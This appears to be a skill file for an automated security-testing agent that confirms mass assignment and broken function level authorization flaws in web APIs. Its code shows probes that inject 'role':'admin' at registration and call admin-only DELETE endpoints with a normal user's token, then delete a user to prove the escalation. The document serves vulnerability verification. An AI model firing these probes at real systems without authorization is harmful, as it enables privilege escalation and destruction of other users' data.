---
name: business-logic
version: 1.0.0
description: Verify business logic flaws (mass assignment, BFLA, price/qty tamper, workflow skip) by re-testing privileged field writes with authenticated and anonymous http_request probes
triggers:
  type:
    - mass_assignment
    - broken_function_level_authorization
  owasp:
    - "API3:2023 - Broken Object Property Level Authorization"
    - "API5:2023 - Broken Function Level Authorization"
  url_pattern: ""
---

# Business Logic Flaws

## Applies when
- `candidate.type` ∈ `{mass_assignment, broken_function_level_authorization}`
- `candidate.owasp_category` is `API3:2023 - Broken Object Property Level Authorization` or `API5:2023 - Broken Function Level Authorization`
- The candidate URL is a write endpoint (`POST` / `PUT` / `PATCH`) that accepts client-supplied fields the user should not control (price, role, isAdmin, balance, discount, ownerId, status), OR a privileged action endpoint (admin-only delete, ban, refund, role-change) called by a non-admin token

## Required evidence
- **Mass assignment:** the flag being stored is NOT proof on its own (per SYSTEM_PROMPT rule 3). CONFIRM by (a) logging in with the escalated account via `capture_auth_token` and performing a privileged action (e.g. delete another user's data) and observing it succeed, OR (b) reading back the created resource through the documented endpoint that exposes the role.
- **BFLA:** a privileged action succeeding without the required authorization — NOT a 403, NOT a redirect.
- **JWT with no `admin` claim does NOT disprove privilege escalation** — roles are often resolved server-side from the token subject (server looks the user up in its DB). Test the server's enforcement, not the token's payload.
- **Negative price / quantity / negative balance / workflow-step skip** are signals — confirm by completing the resulting state-changing action.

## Probe recipe (≤ 2 rounds)

### Round 1 — reproduce the claim (authenticated as normal user)
Send the candidate's write request as a non-privileged user, with the suspect field injected. For mass assignment, append the privileged field to the existing body; for BFLA, send the privileged action as the normal user's token.

```python
# Mass assignment — append role=admin to a registration / profile update
http_request(
    method="POST",
    url=candidate.url,
    headers={"Content-Type": "application/json"},
    body='{"username":"attacker","password":"x","role":"admin"}',
    authenticated=True,
    token_name="normal",
)

# BFLA — call admin-only endpoint with a normal user's token
http_request(
    method="DELETE",
    url=candidate.url,             # e.g. /admin/users/42
    authenticated=True,
    token_name="normal",
)
```

Capture any auth token returned in the response (the `_extract_token_hint` helper will surface it for `auth_token` / `access_token` / `token` keys).

```python
# Persist the escalated token if one is returned
# (manual: parse response, then call capture_auth_token with the value)
capture_auth_token(name="escalated", token=<value from R1 response>)
```

### Round 2 — negative control (anonymous)
Re-send the same write WITHOUT authentication.

```python
http_request(
    method="POST",
    url=candidate.url,
    headers={"Content-Type": "application/json"},
    body='{"username":"attacker","password":"x","role":"admin"}',
    authenticated=False,
)
```

A working negative control is 401 / 403 — the endpoint is auth-gated, the bug is in the authz layer (privilege), not the auth layer (identity). If anonymous ALSO succeeds, this is broken authentication (out of scope — reject and route to a broken-auth skill if available).

## Worked example — mass assignment escalation chain

```python
# Round 1 — register with role injection
http_request(
    method="POST",
    url="https://api.target/api/register",
    body='{"username":"attacker","password":"x","role":"admin"}',
)
# Observation: status=201, body contains auth_token.

# Capture the token (parse from R1 response, then):
capture_auth_token(name="escalated", token=<parsed token>)

# Confirm — perform a privileged action with the escalated token
http_request(
    method="DELETE",
    url="https://api.target/api/admin/users/1",
    authenticated=True,
    token_name="escalated",
)
# Observation: status=200, user 1 deleted — proof the role escalation worked server-side.

# Round 2 — negative control (anonymous register with role)
http_request(
    method="POST",
    url="https://api.target/api/register",
    body='{"username":"x","password":"x","role":"admin"}',
    authenticated=False,
)
# Observation: status=401 — confirms the endpoint is auth-gated.
```

## Worked example — BFLA (admin-only delete as normal user)

```python
# Round 1 — normal user calls admin-only delete
http_request(
    method="DELETE",
    url="https://api.target/api/admin/users/99",
    authenticated=True,
    token_name="normal",
)
# Observation: status=200 — privileged action succeeded without admin role.

# Round 2 — anonymous
http_request(method="DELETE", url="https://api.target/api/admin/users/99", authenticated=False)
# Observation: status=401 — auth-gated; the R1 success proves missing BFLA.
```

## Decision shortcut
- **R1 returns the escalated account AND a subsequent admin-action with `token_name="escalated"` succeeds** → `submit_verdict(verdict="confirmed", rationale="role escalation persisted server-side and privileged action executed", evidence=<admin-action response>)`
- **R1 returns the flag but a subsequent privileged action with `token_name="escalated"` fails (403)** → `submit_verdict(verdict="inconclusive", rationale="flag was accepted in response but server-side enforcement rejected the privileged action", evidence=<both responses>)`
- **R1 still rejects anonymous (good auth) but normal user succeeded at admin action** → `submit_verdict(verdict="confirmed", rationale="BFLA: privileged action succeeded with non-admin token", evidence=<R1 response>)`
- **R1 succeeds anonymously as well** → out of scope (broken auth, not broken authz). `submit_verdict(verdict="rejected", rationale="endpoint is not auth-gated — issue is authentication, not authorization", evidence=<R2 response>)`

## Out of scope
- IDOR / BOLA (cross-tenant object access) — see `idor` skill.
- Broken authentication (password reset / change without current password) — see broken-auth skill if available; SYSTEM_PROMPT lines 69-79 govern.
- Race conditions (parallel double-spend) — single `http_request` probe is the wrong shape; needs concurrent invocation.
